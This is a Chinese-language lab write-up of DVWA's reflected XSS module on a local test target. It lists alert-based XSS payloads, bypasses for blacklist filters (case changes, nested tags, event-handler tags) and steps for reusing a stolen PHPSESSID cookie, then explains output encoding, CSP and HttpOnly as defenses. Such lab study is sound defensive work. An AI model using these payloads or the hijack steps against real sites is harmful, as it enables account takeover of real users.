# DVWA XSS (Reflected) 反射型跨站脚本

## 1. 基本信息
| 项目             | 内容                                     |
| -------------- | -------------------------------------- |
| 靶场             | DVWA (Damn Vulnerable Web Application) |
| 模块             | XSS (Reflected) （反射型跨站脚本）              |
| Security Level | Low                                    |
| 靶机环境           | CentOS 7 + Apache + PHP 5.4 + MariaDB  |
| 测试工具           | Burp Suite、Firefox                     |
| 测试日期           | 2026-12-24                             |

## 2. 漏洞概述
反射型 XSS 的本质和 SQL 注入/命令注入同构：**数据与代码没分离**。
区别只是“执行环境”从 MySQL、Shell 换成了**浏览器 HTML 解析器 / JS 引擎**。

DVWA XSS（Reflected ） 页面输入框让你填名字，提交后页面显示：
```html
<pre>Hello <b>你输入的内容</b></pre>
```
没有任何转义。
输入JS代码 `<script>alert(1)</script>`，服务端原样返回，浏览器看到 `<script>` 标签就执行里面的 JS。页面弹窗 1。

本质是浏览器将用户可控数据当做代码执行，攻击者借用网页漏洞注入恶意脚本，在受害者浏览器运行。

## 3. 复现步骤
### 3.1 Low：正常提交
输入 `test`，页面显示 `Hello test`，URL 变成：
```text
http://192.168.73.135/DVWA/vulnerabilities/xss_r/?name=test#
```
说明输入通过 GET 提交，参数 `name` 回显。

### 3.2 Low：Payload全家桶
```html
<script>alert(1)</script>                    <!-- 最经典 -->
<script>alert(document.cookie)</script>      <!-- 偷 Cookie，最有价值 -->
<img src=x onerror=alert(1)>                 <!-- 图片加载失败触发，绕过 script 过滤的神器 -->
<svg onload=alert(1)>                        <!-- SVG 加载触发 -->
<body onload=alert(1)>                       <!-- body 加载触发 -->
<iframe src=javascript:alert(1)>             <!-- iframe 伪协议 -->
<a href="javascript:alert(1)">click</a>      <!-- 需要点击，社工型 -->
<input autofocus onfocus=alert(1)>           <!-- 自动聚焦触发 -->
<details open ontoggle=alert(1)>             <!-- details 展开触发 -->
```
挨个都试一遍，感受区别和细节差异

### 3.2 Low：alert(document.cookie) 会话劫持
输入JS代码
```html
<script>alert(document.cookie)</script>
```
弹窗获取到cookie，复制完整信息
```text
security=low; PHPSESSID=452rtc4jeocrb2occa2peva4p0
```

#### 方式 A：F12 Console 直接改
1. **开一个隐身窗口**（重要：避免污染正常会话）
2. 访问 `http://192.168.73.135/DVWA/login.php`
3. F12 → Console，输入：

```js
document.cookie = "PHPSESSID=452rtc4jeocrb2occa2peva4p0; path=/";
document.cookie = "security=low; path=/";
```
4. 刷新页面 → **会发现已经登录进去了，而且是受害者（比如 admin）的身份**
> ⚠️ 如果原来已有 PHPSESSID，同名赋值会覆盖，不用手动删。

#### 方式 B：Application 面板改
1. F12 → **Application**（应用）标签
2. 左侧 **Storage → Cookies → http://192.168.73.135**
3. 找到 `PHPSESSID` 那一行，双击 Value 列，粘贴偷来的值
4. 刷新页面 → 登录成功

#### 踩坑点：
登录页 `login.php` 的逻辑是**无状态的**：它不检查你有没有 Cookie，只管渲染一个登录表单。
所以你注入 Cookie 后刷新它，它还是那个登录页——**Cookie 根本没被"消费"**。

#### 方式 C：Burp 改请求头（最"黑客"）
1. 隐身窗口访问 DVWA，Burp 抓任意请求
2. Send to Repeater，把请求头里的 Cookie 改成：
```
GET /DVWA/（login.php删除掉） HTTP/1.1
Cookie: PHPSESSID=452rtc4jeocrb2occa2peva4p0; security=low
```
3. Send → 看旁边响应里就是受害者身份的页面内容
**这种方式的好处**：能直接看到服务器返回的 HTML，证明"身份确实被冒充了"。


### 3.3 Medium：str_replace 三大绕过（大小写/双写/换标签）
#### 3.3.1 源码
```php
$name = str_replace( '<script>', '', $_GET[ 'name' ] );
$html .= '<pre>Hello ' . $name . '</pre>';
```

**逻辑**：把输入里的 `<script>` 字符串**替换成空**。

看起来防住了？**错，漏洞百出**。因为 `str_replace` 有三个致命弱点：
1. **只匹配小写**（区分大小写）
2. **只替换一次**（不循环）
3. **只针对 `<script>` 这一种标签**

#### 3.3.2 三种绕过思路
##### 绕过 1：大小写变形
```html
<Script>alert(1)</Script>
<SCRIPT>alert(1)</SCRIPT>
<sCrIpT>alert(1)</sCrIpT>
```
`str_replace('<script>', ...)` 只认小写，`<Script>` 原样通过 → 浏览器解析 HTML 标签**不区分大小写**​ → 照样执行。

##### 绕过 2：双写（嵌套）
```html
<scr<script>ipt>alert(1)</script>
```
**原理**：`str_replace` 从左到右扫一遍，遇到中间的 `<script>` 就删掉，剩下的 `<scr` + `ipt>` 拼起来变成 `<script>`。

拆解过程：
```
原始：<scr<script>ipt>alert(1)</script>
删除中间的 <script> 后：<script>alert(1)</script>
浏览器执行 → 弹窗
```
> 这个技巧叫 **"双写绕过"**，是所有"单次替换式黑名单"的通病。

##### 绕过 3：换标签（最实用）
既然过滤 `<script>`，那就**不用 script 标签**：
```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
```

### 3.4 High：正则分析与换标签绕过
#### 3.4.1 源码
```php
$name = preg_replace( '/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/i', '', $_GET[ 'name' ] );
```
**这个正则比 Medium 狠得多**，再一次升级，拆开看：
- `/<(.*)s(.*)c(.*)r(.*)i(.*)p(.*)t/i`
- `<` 开头，后面依次出现 `s c r i p t` 六个字母，中间可以有任意字符（`.*`）
- `/i` 表示**不区分大小写**

**它拦住了什么**：

|Payload|是否被拦|
|---|---|
|`<script>`|✅ 拦（s-c-r-i-p-t 顺序出现）|
|`<Script>`|✅ 拦（`/i` 忽略大小写）|
|`<scr<script>ipt>`|✅ 拦（整个字符串含 s...c...r...i...p...t 序列）|
|`<s c r i p t>`|✅ 拦（`.*` 允许中间有空格）|

**Medium 的 大小写变形 和 双写（嵌套） 这里作废了。**

#### 3.4.2 绕过思路：彻底放弃 script 标签
正则只针对"含 script 字母序列的标签"，那就**用完全不含这些字母的标签**：
```html
<img src=x onerror=alert(1)>          <!-- 最常用 -->
<svg onload=alert(1)>
<body onload=alert(1)>
<input autofocus onfocus=alert(1)>
<details open ontoggle=alert(1)>
<video><source onerror=alert(1)>
```
这些标签里**没有任何一个包含 s-c-r-i-p-t 连续序列**，正则完全匹配不到 → 原样输出 → 浏览器执行。
**这就是黑名单防御的根本困境**：你永远列不全所有能执行 JS 的标签和属性。**黑名单天生打不过 XSS。**


### 3.5 Impossible：唯一正确的做法
```php
$name = htmlspecialchars( $_GET[ 'name' ] );
```
`htmlspecialchars()` 把五个特殊字符转成 HTML 实体：

|原字符|转义后|
|---|---|
|`<`|`&lt;`|
|`>`|`&gt;`|
|`&`|`&amp;`|
|`"`|`&quot;`|
|`'`|`&#039;`|

**效果**：
输入 `<script>alert(1)</script>`，页面显示的是**字面文本**​ `<script>alert(1)</script>`，浏览器把它当普通文字渲染，**不执行**。
输入`<script>alert(document.cookie)</script>`，页面显示的是**字面文本**​ `<script>alert(1)</script>`，浏览器把它当普通文字渲染，**不执行**。
为什么这是正解？ 
因为它是**白名单思维**——不猜攻击者会用什么标签，而是把所有可能构成标签的字符全部"降级"成文本。**输出编码是 XSS 防御的唯一根本手段**，其他都是辅助。

### 3.6 防御体系汇总

| 防御手段                      | 层级        | 有效性      | 说明                 |
| ------------------------- | --------- | -------- | ------------------ |
| `str_replace('<script>')` | 黑名单       | ❌ 极弱     | 大小写、双写、换标签全绕       |
| 正则过滤 script               | 黑名单       | ❌ 弱      | 换标签即破，还会误杀         |
| **`htmlspecialchars()`**​ | **输出编码**​ | ✅ **强**​ | 根本手段               |
| CSP（内容安全策略）               | 浏览器层      | ✅ 强      | 禁止内联脚本、限制脚本源       |
| `HttpOnly` Cookie         | 会话层       | ✅ 强      | 即使 XSS 也偷不到 Cookie |
| 输入校验（白名单字符）               | 输入层       | ⚠️ 辅助    | 易误伤正常业务            |




### 3.7 Python 脚本：反射型检测器
详见[xss_reflected](xss_reflected.py)


## 4. 危害说明
1. 窃取用户身份信息
攻击者可直接读取用户当前站点的会话Cookie，拿到后就能冒用用户账号身份登录，完全接管账户权限。
2. 冒用身份执行操作
无需登录状态，脚本就能以当前用户的身份发起请求，完成发内容、加好友、改密码甚至转账等各类操作。
3. 窃取隐私与实施诈骗
恶意脚本可读取页面内的手机号、身份证号、交易记录等敏感信息，还能伪造页面弹窗诱导用户输入银行卡密码。
4. 扩大攻击影响范围
高流量页面上的XSS可发起DDoS攻击拖垮站点，还能繁殖XSS蠕虫，批量感染其他访问该页面的用户。
5. 作为复杂攻击入口
XSS常被用作攻击链初始环节，结合其他漏洞进一步获取服务器权限、修改网站配置甚至入侵内网设备。

## 5. 防御方案
1. 开发者侧防护
对所有用户提交的内容做严格输入校验，输出到页面前必须转义特殊字符htmlspecialchars，阻止脚本被当作代码执行。
2. 站点配置优化
给会话Cookie设置 HttpOnly 属性，让恶意脚本无法直接读取Cookie内容，同时启用内容安全策略CSP限制脚本来源。
3. 普通用户防护
不点击陌生短链接、来源不明的网页链接，不在非信任站点输入敏感信息，及时更新浏览器到最新安全版本。


## 6. 复盘与坑
- 坑1：alert拿到了cookie，然后进行“会话劫持”卡在了login.php中，一直刷新也没有登录进去。后来切换到 首页，一刷新进去了。
- 坑2：
- 学到：通过F12 里面的Console和Application 面板来修改cookie；burp Repeater重放器，通过修改抓包请求，理解的更深入了。
- 学到：查看了一下PHP服务器上session文件，对 PHP session 的**序列化数据** 有了初步的认识，以及 偷 token字段，给后期的session反序列化及漏洞打下基础。